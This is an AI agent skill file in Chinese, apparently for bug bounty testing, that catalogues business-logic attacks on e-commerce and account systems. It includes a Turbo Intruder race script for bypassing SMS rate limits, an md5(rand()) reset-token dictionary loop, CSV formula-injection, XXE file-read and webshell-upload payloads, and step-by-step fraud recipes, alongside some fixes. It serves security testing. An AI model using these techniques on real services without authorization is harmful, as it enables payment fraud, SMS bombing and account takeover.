---
name: business-logic-vulnerabilities
description: >-
  业务逻辑测试入口与攻击手册。适用于工作流滥用、竞态条件、价格篡改/负数、优惠券与库存滥用、审批/配额/邀请等多步骤状态攻击，以及 API/上传/对象权限相关的逻辑利用链场景。
---

# SKILL: 业务逻辑漏洞 — 专家攻击手册

> **AI 加载说明**：业务逻辑缺陷对扫描器不可见，且在漏洞赏金中回报很高。本 skill 覆盖竞态条件、价格篡改、工作流绕过、优惠券/邀请滥用、负数值以及状态机攻击。这些都需要人工推理，而非自动化。对于具体的利用技术（支付精度/溢出、验证码绕过、密码重置缺陷、用户枚举），加载配套的 [SCENARIOS.md](./SCENARIOS.md)。对于工作流方法本身（建模 → 状态机 → 攻击面矩阵 → 人工判断），加载 [METHODOLOGY.md](./METHODOLOGY.md)。对于逐模块检查项，加载 [CHECKLIST.md](./CHECKLIST.md)。

### 配套文件

| 文件 | 何时加载 |
|---|---|
| [METHODOLOGY.md](./METHODOLOGY.md) | 需要五阶段工作流、攻击面 5×N 矩阵、人工判断决策树时 |
| [CHECKLIST.md](./CHECKLIST.md) | 按模块逐项排查目标（登录 / 注册 / 支付 / IDOR / 隐私），并希望拿到每条检查项的“原因 + 验证方法”时 |
| [SCENARIOS.md](./SCENARIOS.md) | 深入钻研支付精度/溢出、验证码绕过、密码重置、枚举、前端绕过时 |

### 扩展场景

在以下情况也需要加载 [SCENARIOS.md](./SCENARIOS.md)：
- 支付精度与整数溢出攻击 — 32 位溢出变为负数、小数舍入利用、负运费
- 支付参数篡改检查清单 — price、discount、currency、gateway、return_url 字段
- 条件竞态实战模式 — 并行使用优惠券、使用 Burp 分组发送实现礼品卡双花
- 验证码绕过技术 — 丢弃验证请求、删除参数、清除 Cookie 重置计数器、用 tesseract 做 OCR
- 任意密码重置 — 可预测 token（`md5(username)`）、会话替换攻击、注册覆盖
- 用户信息枚举 — 登录错误信息差异、跨端点重组脱敏数据、base64 uid Cookie 操纵
- 前端限制绕过 — 用数组参数提交多张优惠券（`couponid[0]`/`couponid[1]`）、移除 `disabled`/`readonly` 属性
- 应用层 DoS 模式 — 正则回溯、WebSocket 滥用

---

## 何时使用

- 目标涉及优惠券、库存、支付、审批、配额、邀请、试用或状态转换
- 问题不在解析器层面，而在于检查何时发生以及检查了哪些业务条件
- 你怀疑存在竞态条件、工作流绕过、价格篡改、负值、叠加折扣或多步骤缺陷

## 推荐流程

1. 先梳理关键业务状态和一次性操作
2. 再检查 check-then-act 窗口、顺序依赖或缺失的跨步骤授权
3. 如果利用链依赖 API、上传或对象权限，转向对应技能补全路径：[api-sec](../api-sec/SKILL.md)、[auth-sec](../auth-sec/SKILL.md)、[file-access-vuln](../file-access-vuln/SKILL.md)

---

## 1. 价格与数值篡改

### 负数量 / 负价格
许多应用只校验“amount > 0”，却不校验币种：
```
Add to cart with quantity: -1
Update quantity to: -100
{
  "quantity": -5,
  "price": -99.99     ← may be accepted
}
```
**影响**：账户收到余额入账、免费获得商品、银行转账反向进行。

### 小数数量 — “0元购”案例
讲师实战案例：某电商 App 接受**小数 `quantity`**，因为后端信任了客户端传来的浮点值：
```json
// Cart item:
{"id": 114016, "skuQty": 0.02}
// Original price ¥500 → final price ¥10
// Variant on a food delivery app:
// FoodNum=0.01 → 68元 商品 实付 0.68元
```
原理：服务端直接计算 `unit_price * quantity` 而未强制 `quantity ∈ Z+`，因此一个 2% 的“碎片订单”只付 2% 的价格，却发出完整商品。复现方式：拦截购物车提交 → 将 `skuQty` / `FoodNum` 设为 `0.02` → 完成结算。

### 删除必填字段 — 强制降级为免费档
运动活动报名：涉及付费奖品时服务端会返回 `"payType": "paid"`；如果把客户端请求**编辑为完全省略 `prizeIdList`**，服务端就会回退到 `"payType": "free"`，并创建一条本应付费的报名记录。
```json
// Original
{"prizeIdList": ["6264e6948fe587000113e2d9"], ...}
// Modified — array removed entirely
{"prizeIdList": [], ...}
// Server response:
{"ok": true, "payType": "free"}
```
这是一个参数存在性信任缺陷 — 后端把“字段缺失”当成“没有需要强制付费的项目”，因此修复方式是要求该字段必须存在，并在服务端校验其内容。

### 整数溢出
```
quantity: 2147483648   ← INT_MAX + 1 overflows to negative in 32-bit
price: 9999999999999   ← exceeds float precision → rounds to 0
```
真实案例：设置 `amount=999999999` 触发了溢出路径，系统最终把应付金额存成了 `0`。**触发溢出测试前务必先沟通协调** — 这类测试有时会让支付服务崩溃。

### 舍入操纵
```
Item price: $0.001
Order 1000 items → each rounds down → total = $0.00
```
真实的“半价充值”缺陷：输入 `¥0.019` 进行充值。支付网关只扣 `¥0.01`（向下舍入到分），但钱包入账 `¥0.02`（向上舍入）。每轮净赚 `¥0.01`，重复操作即可免费增长余额。

### 汇率延迟
```
1. Deposit using currency A at rate X
2. Rate changes
3. Withdraw using currency A at new rate → profit from rate difference
```

### 通过优惠叠加实现免费升级
测试组合使用折扣码、邀请奖励、新用户福利：
```
Apply promo: FREE50  → 50% off
Apply promo: REFER10 → additional 10%
Apply loyalty points → additional discount
Total: -$5 (free + credit)
```

---

## 2. 竞态条件

**概念**：两个操作同时运行，在第一个操作完成其“检查-更新”周期之前，第二个操作已经进入。

### 双花 / 重复兑换
```bash
# Send same request simultaneously (~millisecond apart):
# Use Burp Repeater "Send to Group" or Race Conditions tool:

POST /api/use-coupon    ← send 20 parallel requests
POST /api/redeem-gift   ← same coupon code, parallel
POST /api/withdraw-funds ← same balance, parallel

# If check and update are non-atomic:
# Thread 1: check(balance >= 100) → TRUE
# Thread 2: check(balance >= 100) → TRUE (before Thread 1 deducted)
# Thread 1: balance -= 100
# Thread 2: balance -= 100 → BOTH succeed → double-spend
```

### 使用 Burp Suite 测试竞态条件
```
1. Capture request
2. Send to Repeater → duplicate 20+ times
3. "Send group in parallel" (Burp 2023+)
4. Check: did any duplicate succeed?
```

### Turbo Intruder — 绕过按号码的短信频率限制
真实案例：当普通请求返回 `"该号码短时间内申请发送短信次数过多，拒绝发送"` 时，通过 Turbo Intruder 以高并发发送**同一 payload**，即可击穿简单的计数器：
```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=30,
                           requestsPerConnection=10,
                           pipeline=False)
    for i in range(30):
        engine.queue(target.req, target.baseInput, gate='race1')
    engine.openGate('race1')
```
结果：按手机号的限流器发生竞态，大量请求漏过，生成多个不同的验证码（真实短信轰炸案例）。根因：计数器自增与读取不是原子操作。

### 多设备并发订阅 VIP
真实案例：某服务提供**仅首月优惠**。在多台设备（A、B、C）上都在任何支付完成前打开支付页，然后依次完成支付。服务端只在**第一次**请求时检查“是否新用户”，因此后续所有请求都会继承优惠，而且 VIP 时长会叠加。
```
Normal: 下单 → 支付 → 充值会员 → 第二次下单 → 服务端校验 "已是新人" → 拒绝
Bypass: 设备A: 进入支付页 (锁定优惠资格)
        设备B: 进入支付页 (并发锁定)
        设备A: 完成支付 → VIP +1月 (优惠价)
        设备B: 完成支付 → VIP +1月 (仍按优惠价)
```
同样的手法也适用于“补差价升级会员” — 并发充值会让时长多次叠加。

### 账号注册竞态
```
Register with same email simultaneously → two accounts created → data isolation broken
Password reset token race → reuse same token twice
Email verification race → verify multiple email addresses
```

### 通过竞态绕过限制
```
"Claim once" discounts, freebies, "first order" bonus:
→ Send 10 parallel POST /claim requests
→ Race window: all pass the "already claimed?" check before any write
```

---

## 3. 工作流 / 步骤跳过绕过

### 支付流程绕过
```
Normal flow:
  1. Add to cart
  2. Enter shipping info
  3. Enter payment (card/wallet)
  4. Click confirm → payment charged
  5. Order confirmed

Attack: Skip to step 5 directly
POST /api/orders/confirm {"cart_id": "1234", "payment_status": "paid"}
→ Does server trust client-sent payment_status?
```

### 多步验证跳过
```
Password reset flow:
  1. Enter email
  2. Receive token
  3. Enter token
  4. Set new password (requires valid token from step 3)

Attack: Try going to step 4 without completing step 3:
POST /reset/password {"email": "victim@x.com", "token": "invalid", "new_pass": "hacked"}
→ Does server check that token was properly validated?

Or: Try token from old/expired flow → still accepted?
```

### 2FA 绕过
```
Normal flow:
  1. Enter username + password → success
  2. Enter 2FA code → logged in

Attack: After step 1 success, go directly to /dashboard
→ Is session created before 2FA completes?
→ Does /dashboard require 2FA-complete check or just "authenticated" flag?
```

### Filter 路径截断绕过 — `..//` 与 `;`

来自 Java Web 课程的审计实战案例：手工实现的 Servlet `Filter` 通过检查 URI 字符串来校验登录状态。有两种可靠的绕过方式：

```
Path-traversal truncation (../):
  Protected:   http://target/FilterDemo/index.jsp        → 302 to /login
  Bypass:      http://target/FilterDemo/../../index.jsp  → 200 (filter sees "../../", URL parser collapses)

Semicolon truncation (;):
  Protected:   http://target/admin/doLogin.action        → 302 to /login
  Bypass:      http://target/;/admin/doLogin.action      → 200
                              ^
                              Servlet container treats segment after ; as "path parameter",
                              filter that uses request.getRequestURI() sees "/;/admin/doLogin.action",
                              doesn't match its protected-prefix "/admin/", lets the request through,
                              but the dispatcher then routes to the real /admin/doLogin.action handler.
```

**修复**：切勿使用 `request.getRequestURI()` 做安全校验；应使用 `request.getServletPath()`，它是规范化后的 Servlet 映射路径：
```java
// Vulnerable
String uri = request.getRequestURI();   // /;/admin/doLogin.action
// Safe
String path = request.getServletPath(); // /admin/doLogin.action
```

审计 Java 代码时，grep `request.getRequestURI()` 并与 `Filter`/`startsWith`/`indexOf("/admin")` 模式配对检查 — 这些是直接的危险信号。

### 实名认证重放重置

一条故意让实名认证失败、从而**重新打开**编辑流程的欺诈路径：
```
1. Submit real-name auth with intentionally wrong cardNumber
   → server returns "code:200, msg:success, ok:true" but flow shows "驳回 / 等待审核"
2. Because the server marks state as "rejected" but doesn't lock the user, the UI lets the
   account go back into the "edit identity" state
3. Now resubmit with another (possibly stolen) identity
   → real-name binding repeats indefinitely, defeating anti-addiction lock and enabling account resale
```
防御：被驳回的实名提交必须锁定账号 / 要求人工审核，而不是循环回到编辑器。

### 无需付款即可发货
```
  1. Add item to cart
  2. Enter shipping address
  3. Select payment method (credit card)
  4. Apply promo code (100% discount or gift card)  
  5. Final amount: $0
  6. Order placed

Attack: Apply 100% discount code → no actual payment processed → item ships
```

---

## 4. 优惠券与邀请滥用

### 优惠券叠加
```
Test: Can you apply multiple coupon codes?
Test: Does "SAVE20" + promo stack to >100%?
Test: Apply coupon, remove item, keep discount applied, add different item
```

### 邀请循环
```
1. Create Account_A
2. Register Account_B with Account_A's referral code → both get credit
3. Create Account_C with Account_B's referral code
4. Ad infinitum with throwaway emails
→ Infinite credit generation
```

### 优惠券 = 固定金额用于可变价商品
```
Coupon: -$5 off any order
Buy item worth $3, use -$5 coupon → net -$2 (credit balance)
```

---

## 5. 账号 / 权限逻辑缺陷

### 邮箱验证绕过
```
1. Register with email A (legitimate, verified)
2. Change email to B (attacker's email, unverified)
3. Use account as verified — does server enforce re-verification?

Or: Change email to victim's email → no verification → account claim
```

### 密码重置 Token 绑定
```
1. Request password reset for your account → get token
2. Change your email address (account settings)
3. Reuse old password reset token → does it still work for old email?

Or: Request reset for victim@target.com
    Token sent to victim but check: does URL reveal predictable token pattern?
```

### OAuth 账号关联滥用
```
1. Have victim's email (but not their password)
2. Register with victim's email → get account with same email
3. Link OAuth (Google/GitHub) to your account
4. Victim logs in with Google → server finds email match → merges with YOUR account
```

### Cookie 替换 — 水平/垂直越权

审计视频中的教科书级 IDOR 演示：
```
1. Login as super-admin → capture request, copy Cookie (JSESSIONID/Token)
2. Logout, login as plain user → capture another request to the SAME endpoint
3. Replay the plain-user request, but swap the Cookie value with the admin's token
4. If the response returns admin-only data → vertical escalation
   If it returns another-user's data → horizontal escalation
```
一个常见的伴随缺陷：`/oa/emp/list` 在**没有 Cookie 时返回 HTTP 302 跳转到 /login**，但**携带任意普通用户 Cookie 时却返回 200 和完整数据** — 这意味着唯一的检查只是“是否已登录？”，而不是“是否有权访问该端点”。

### 数据库不一致导致的权限残留

来自第二期审计课程的微妙案例：管理界面显示角色 X 的权限 `user:list` 已被撤销，但查询 SQL 数据会发现：

```sql
SELECT * FROM sys_menu WHERE role_id = 2;
-- two rows for the same menu_id "user:list"
```

界面的“移除权限”只删除了一行；重复的那一行让 API 依然可访问。用以下语句验证：
```sql
SELECT menu_id, COUNT(*) FROM sys_menu GROUP BY menu_id, role_id HAVING COUNT(*) > 1;
```

经验：当界面显示权限已撤销但 API 仍然可用 → 检查底层 RBAC 表是否存在重复行 / 孤立授权。

### 弱随机密码重置 Token

Windows 上的 PHP / 旧技术栈使用 `rand()`，其 `RAND_MAX = 32768`。如果重置链接使用
`/resetpassword.php?id=md5(rand())`，整个密钥空间都可以预先计算：
```php
$a = 0;
for ($a = 0; $a <= 32768; $a++) {
    $b = md5($a);
    echo $b . "\r\n";
}
```
用生成的字典逐条尝试 `/resetpassword.php?id=<hash>` — 当某条返回有效的重置页面时，就可以修改受害者的密码。审计任何最终会调用 `rand()`、`mt_rand()`（未播种）、`Random()`（C# 默认种子）等的 token 生成逻辑。

---

## 6. API 业务逻辑缺陷

### 对象状态操纵
```
order.status = "pending"
→ PUT /api/orders/1234 {"status": "refunded"}   ← self-trigger refund
→ PUT /api/orders/1234 {"status": "shipped"}    ← mark as shipped without shipping
```

### 交易复用
```
1. Initiate payment → get transaction_id
2. Complete purchase
3. Reuse same transaction_id for second purchase:
   POST /api/checkout {"transaction_id": "USED_TX", "cart": "new_cart"}
```

### 限额计数操纵
```
Daily transfer limit = $1000
→ Transfer $999, cancel, transfer $999 (limit not updated on cancel)
→ Parallel transfers (race condition on limit check)
→ Different payment types not sharing limit counter
```

### Java Web“无 Filter、无 Spring Security”反模式

利于审计的迹象：一个 Spring Boot 项目**没有**引入 `spring-boot-starter-security`，且没有任何 `Filter` 类。这意味着除非开发者手工在每个方法中检查会话，否则每个 controller 对 `guest` 都是完全敞开的。复现：
```bash
# Inside the source tree
find . -name "*.java" -exec grep -l "Filter" {} \;     # likely empty
find . -name "*.java" -exec grep -l "@PreAuthorize\|@Secured" {} \;
```
如果两者都为空，预计几乎所有 API 都未授权。审计演示中的例子：
```java
public Result score(@RequestParam("userId") Integer userId) {
    Score score = scoreService.selectScoreByUserId(userId);
    return Result.success(score);
}
```
没有校验 `userId` 是否与会话中已登录用户匹配 → 水平 IDOR。更糟的是，同一个端点**不带任何 Cookie** 也能用，因为没有任何全局的强制认证。

### Spring Security `antMatchers` 覆盖缺口

审计视频还展示了一个部分加固的 Spring Security 配置，例如：
```java
.antMatchers("/system/user/info").authenticated()
.antMatchers("/system/menu/**").hasRole("admin")
```
常见错误是规则覆盖面过窄 — 例如 `/system/user/info` 受保护，但 `/system/user/list` 不受保护；或者 `/system/menu/**` 仅限管理员，但 `/system/dept/treeData` 是开放的。把 controller 注解（`@PreAuthorize("@ss.hasPermi('system:user:list')")`）与 SecurityConfig 交叉核对 — 每个带注解的端点都必须同时映射到 SecurityConfig 规则。重构之后出现不一致很常见。

---

## 7. 订阅 / 档位混淆

```
Free tier: cannot access feature X
Paid tier: can access feature X

Attack: 
- Sign up for paid trial → enable feature X → downgrade to free
  → Does feature X get disabled on downgrade? 
  → Can you continue using feature X?

Or:
- Inspect premium endpoint list from JS bundle
- Directly call premium endpoints with free account token
→ Server checks subscription for UI but not API?
```

### 媒体直链泄露 — VIP 资源绕过

来自健身/学习类 App 的真实案例：客户端请求课程详情时，JSON 响应中嵌入了原始媒体 URL：
```http
GET /gerudo/v2/liveCourse/625020ce8f002700010554c1/detail HTTP/1.1
{
  "previewPullUrl": "http://app-live.../live/app-live_625020ce8f002700010554c2_Preview.flv"
  ...
}
```
在**所有**详情 / 预览 / 播放响应中搜索以下关键词：
```
.flv  .m3u8  .mp4  .mp3  videoUrl  downloadUrl  streamUrl  previewPullUrl
```
对每个命中项，匿名重放该 URL（curl、VLC、`https://bilibili.github.io/flv.js/demo/` 的 flv.js 演示）。如果该 URL 在没有会话的情况下也能播放，就说明你绕过了 VIP 门控。防御：使用绑定用户/IP/Referer 的短期签名 URL，而不是原始资源路径。

### 资源 ID 替换 — 免费 → 付费课程

伴随缺陷：免费课程详情返回 `{"id": "60caa21e853f5c1651b27c1b", ...}`。把 URL 中的 ID 替换为已知的付费课程 ID。如果响应结构保持不变且包含可播放 URL → 付费内容的 IDOR。防御：在每次详情调用中校验**归属关系**，而不仅仅是“是否已登录”。

---

## 8. 文件上传业务逻辑

如需超出纯逻辑缺陷之外的完整上传攻击工作流，也请加载：

- [不安全文件上传](../upload-insecure-files/SKILL.md)

```
Upload size limit: 10MB
→ Upload 10MB → compress client-side → server decompresses → bomb?
(Zip bomb: 1KB zip → 1GB file = denial of service)

Upload type restriction:
→ Upload .csv for "data import" → inject formulas: =SYSTEM("calc")
  (CSV injection in Excel macro context)
→ Upload avatar → server converts → attack converter (ImageMagick, FFmpeg CVEs)

Storage path prediction:
→ /uploads/USER_ID/filename
→ Can you overwrite other user's file by knowing their ID + filename?
```

---

## 9. 测试思路

```
For each business process:
1. Map the INTENDED flow (happy path)
2. Ask: "What if I skip step N?"
3. Ask: "What if I send negative/zero/MAX values?"
4. Ask: "What if I repeat this step twice?" (idempotency)
5. Ask: "What happens if I do A then B instead of B then A?"
6. Ask: "What if two users do this simultaneously?"
7. Ask: "Can I modify the 'trusted' status fields?"
8. Think from financial/resource impact angle → highest bounty
```

关于正式的五阶段工作流 — 业务建模 → 状态机 → 攻击面矩阵 → 检查清单驱动测试 → 人工判断 — 加载 **[METHODOLOGY.md](./METHODOLOGY.md)**。其中包含用于回答“我盯着一个请求，不知道先试什么”的单页决策树（`Q1 ~ Q7`）。

---

## 10. 高影响检查清单

完整的逐模块清单（登录 / 注册 / 密码找回 / 支付 / 优惠券 / 订单 / IDOR / 隐私 / VIP / URL 跳转 / Cookie 与 Token / 竞态 / 评论），包含 `why` 和 `verify` 两列 — 加载 **[CHECKLIST.md](./CHECKLIST.md)**。

下面浓缩的高影响条目是“如果你只有 30 分钟，先打这些”的集合：

### 电商 / 支付
```
□ Negative quantity / decimal quantity (skuQty=0.02, FoodNum=0.01) in cart
□ Drop required fields (delete prizeIdList) to coerce free tier
□ amount=999999999 integer overflow → final 0
□ Apply multiple conflicting coupons via array params
□ Race condition: double-spend gift card / same coupon
□ Skip payment step directly to order confirmation  
□ Server-trusted client status fields (payment_status=paid, success:true)
□ Refund without return (trigger refund on delivered item via state change)
□ Multi-device concurrent VIP subscription / 补差价升级
□ Currency rounding exploitation (¥0.019 charge → ¥0.02 wallet credit)
```

### 认证 / 账号
```
□ 2FA bypass by direct URL access after password step
□ Filter bypass: ../../path traversal truncation, ;path-parameter truncation
□ Password reset token reuse after email change
□ Weak random reset token: md5(rand()) on Windows PHP, predictable seed
□ Email verification bypass (change email after verification)
□ OAuth account takeover via email match
□ Register with existing unverified email
□ Cookie replacement (admin → user / user → another user)
□ Real-name verification "故意填错" replay-to-reset
```

### 订阅 / 限制 / 资源
```
□ Access premium features after downgrade
□ Exceed rate/usage limits via parallel requests (Turbo Intruder)
□ Referral loop for infinite credits
□ Free trial ≠ time-limited (no enforcement after trial)
□ Direct API call to premium endpoint without subscription check
□ Free-course ID swap to paid-course ID (IDOR on resource)
□ Direct media URL exposure in JSON (.flv / .m3u8 / .mp4 in response)
□ Server-side RBAC residue (sys_menu duplicate rows)
□ Java Web no-Filter / Spring Security antMatchers gap
```

---

## 11. 汇总检查清单（2 小时全面扫描）

第 10 节的清单是“30 分钟捞钱版”。本清单是下一层：
当你有一两个小时，想在全部九类业务面上做一次防御级
扫描时使用。它先按业务面组织，再按业务面内的攻击机制
组织，因此你可以纵向阅读某一列来了解“这个端点可能存在
哪些类别的缺陷”，也可以横向阅读某一行来了解“这个攻击
还适用于哪里”。

如需包含复现步骤和每项工具的完整 `item / why / verify` 三元组，加载 **[CHECKLIST.md](./CHECKLIST.md)**。本节
只保留条目行，便于快速浏览。

### 11.1 登录 / 认证
```
□ Username enumeration via response diff (msg / status code / timing)
□ Username enumeration via SMS-send response (sent vs not-registered)
□ Brute force without lockout (no rate limit on failed login)
□ Default / weak credentials (admin/admin, root/123456) on backend & infra
□ 2FA bypass via direct URL after password step / replay 2FA token
□ Client-trusted login flag (status=success, is_login=true in response body)
□ Third-party / SSO callback IDOR (modify uid in callback to take over)
□ Biometric liveness bypass (replay static photo / pre-recorded video)
□ Open redirect in login/register (return_url, redirect, callback param)
□ Hardware-key signature replay / forgery (USB-Key, PKI cert)
```

### 11.2 注册
```
□ Username / phone / email enumeration via "already exists" response
□ Password strength only enforced client-side (set 123456 server-side)
□ Skip multi-step registration (POST final step directly, miss email verify)
□ Verification code not enforced (empty / random / fixed value passes)
□ SMS / email code replay (same code used twice or across users)
□ Re-register same username after logout, inherit old data / privileges
□ Anti-fraud bypass via N similar virtual accounts (same device, diff email)
□ Mass-register replay-protection missing (no nonce on submit step)
```

### 11.3 密码找回 / 重置
```
□ Reset target tampering (uid / email / phone in submit step)
□ Reset token predictable (timestamp-derived, weak hash, short random)
□ Cross-user token reuse (A's reset_token, change B's password)
□ Old-password check missing on logged-in change-password endpoint
□ Skip code-verify step, hit final reset endpoint directly
□ Reset link / answer / token leaked in HTML or JS source
□ Reset token has no expiry / not invalidated after use
□ Reset code base64-only "obfuscated" in response
□ Inconsistent identity across multi-step flow (reset_token from step 2
  reusable in step 4)
□ Old session not revoked after email/phone re-bind
```

### 11.4 会话 / Token
```
□ Session fixation: pre-login session id remains valid after login
□ Token not bound to user/IP/device (steal cookie → use anywhere)
□ Forged token: weak algorithm md5(username + timestamp), no server salt
□ Stale token still accepted after logout / expiry (no blacklist)
□ Cookie tampering (uid / role / is_admin in cookie trusted server-side)
□ State-machine replay (replay "claim red packet" → re-claim)
□ Anti-replay missing on one-time tokens (CSRF token, OTP, nonce)
□ Sensitive credentials (token, answer, key) hardcoded in front-end JS
□ Privileged session created from public Session ID without re-auth
□ Token works cross-environment (different IP, different UA, no validation)
```

### 11.5 支付 / 订单
```
□ Amount tampering: amount = 0.01 / 0 / negative / 0.001
□ Quantity tampering: quantity = -1 / 0.01 / 1.5 / 999999999
□ Integer overflow: quantity * price wraps to 0 or negative
□ Floating-point precision exploit (multi-decimal, accumulated rounding)
□ Currency code swap (CNY → JPY/RUB at same numeric value)
□ Coupon / discount field forge (coupon_id, discount=, free_shipping=true)
□ Item ID swap: replace product_id with cheaper SKU at checkout
□ Signature / sign-field bypass (drop sign param, use stale sign)
□ Payment-callback forgery (status=paid posted to internal callback)
□ Replay paid request → multiple shipments / multiple credit
□ Race / concurrency: oversell, double-spend gift card, double redeem coupon
□ Refund without losing the merchandise / virtual rights
□ VIP duration tampering (days=999, months=120, period=-1)
□ Receiver-account redirect (merchant_id / receiver_account swap on withdraw)
□ Negative shipping / fee fields decreasing total (shipping_fee = -500)
□ Concurrent topup-then-refund draining (refund > topup in race window)
□ Pricing rule transition window (price changes at T, replay at T-ε with old rule)
□ Currency rounding micro-arbitrage (charge 0.019 → wallet credit 0.02)
□ Multi-channel inconsistency (online vs cash-on-delivery vs balance pay)
```

### 11.6 IDOR / 授权
```
□ Horizontal IDOR: uid / order_id / resource_id swap to victim's
□ Vertical IDOR: role / type / level field set to admin in request
□ Hidden field tampering (data-user-id in HTML / JS state)
□ Email / phone re-bind without verifying old binding
□ UID vs session-token consistency missing (token belongs to A, uid sent as B)
□ Predictable / sequential resource IDs (gift IDs, share-link IDs)
□ Resource enumeration on order / coupon / share / trip-detail endpoint
□ Multi-entry inconsistency: web blocks, mobile API doesn't
□ State-machine illegal transition (claim reward without paying / shipping
  before order paid)
□ Hidden / undocumented admin endpoint accessible without admin auth
□ Cross-role function call (user calls merchant API, rider API, etc.)
□ Privilege via concurrent action (request role-elevation race condition)
```

### 11.7 验证码
```
□ Code returned in plaintext in HTTP response (body / header / JS var)
□ Receiver tampering: change phone / email param to attacker-controlled
□ Empty / fixed code accepted (000000, blank, "test")
□ Drop the code field entirely → request still succeeds
□ Cross-account reuse (A's valid code accepted on B's flow)
□ One-time enforcement missing (same code reusable until expiry)
□ Brute force 4-6 digit code (no attempt limit, no lockout)
□ SMS / email bombing (no rate limit per IP / per phone / no graphical CAPTCHA)
□ Front-end-only "send-success" status (server says fail, FE says success)
□ Code not bound to session (code generated for A, used in B's session)
```

### 11.8 文件上传
```
□ Content-Type bypass (Content-Type: image/jpeg, body is PHP)
□ Extension trick: double ext (.php.jpg), case mix (.Php), null byte, ;path
□ Filename path traversal (filename=../../webshell.php)
□ File-content polyglot (image with embedded PHP / shell)
□ Office XML repack (unzip docx → inject XML → rezip → upload)
□ XXE via .xml / .dtd upload endpoint
□ Backend-only upload (admin login → upload → exec)
□ Upload race: upload + parallel access before AV scan / cleanup
□ ZIP bomb (1KB → 1GB on server, decompress DoS)
□ CSV formula injection (=SYSTEM("calc"), =cmd|'/c calc'!A1)
□ Storage path predictable / overwritable across users (/uploads/UID/file)
□ Image converter / parser CVE (ImageMagick, FFmpeg, pillow)
```

### 11.9 CSRF / SSRF / XXE
```
□ XXE file read (<!ENTITY x SYSTEM "file:///etc/passwd">)
□ XXE blind via OOB (parameter entity → DNSLog / Burp Collaborator)
□ SSRF via image-import / webhook / preview URL (file://, http://127.0.0.1)
□ SSRF via FTP / gopher / jar / php-wrapper / dict protocols
□ XML parser dangerous wrappers enabled (php://expect, expect://)
□ Out-of-band detection for blind injection (DNSLog confirms server hit)
□ CSRF on state-changing endpoint (no token, no SameSite, no origin check)
□ Payment / withdrawal CSRF via auto-submitting hidden form
□ Login CSRF (force victim to log into attacker account)
□ JSONP / JSONP-callback exploitation as CSRF read primitive
```

### 如何使用本节

1. 打印或截图与目标业务面相关的 1-2 个小节。
2. 对每个 `□` 标记：NOT-APPLICABLE / NOT-VULN / VULN / NEEDS-RECHECK。
3. 记录证明该缺陷存在（或证明其不存在）的确切端点 + 参数 + payload，
   以便报告可复现。
4. 当某个条目触发了意外情况时，将其与 `METHODOLOGY.md` 的 Q1~Q7 决策树
   交叉参考 — 决策树会告诉你相邻的哪些条目很可能也存在漏洞。
5. 如需每个条目的深入 payload / 可直接运行的 curl 命令 / Burp 截图，
   加载 `CHECKLIST.md`（完整三元组）和 `SCENARIOS.md`（真实案例）。
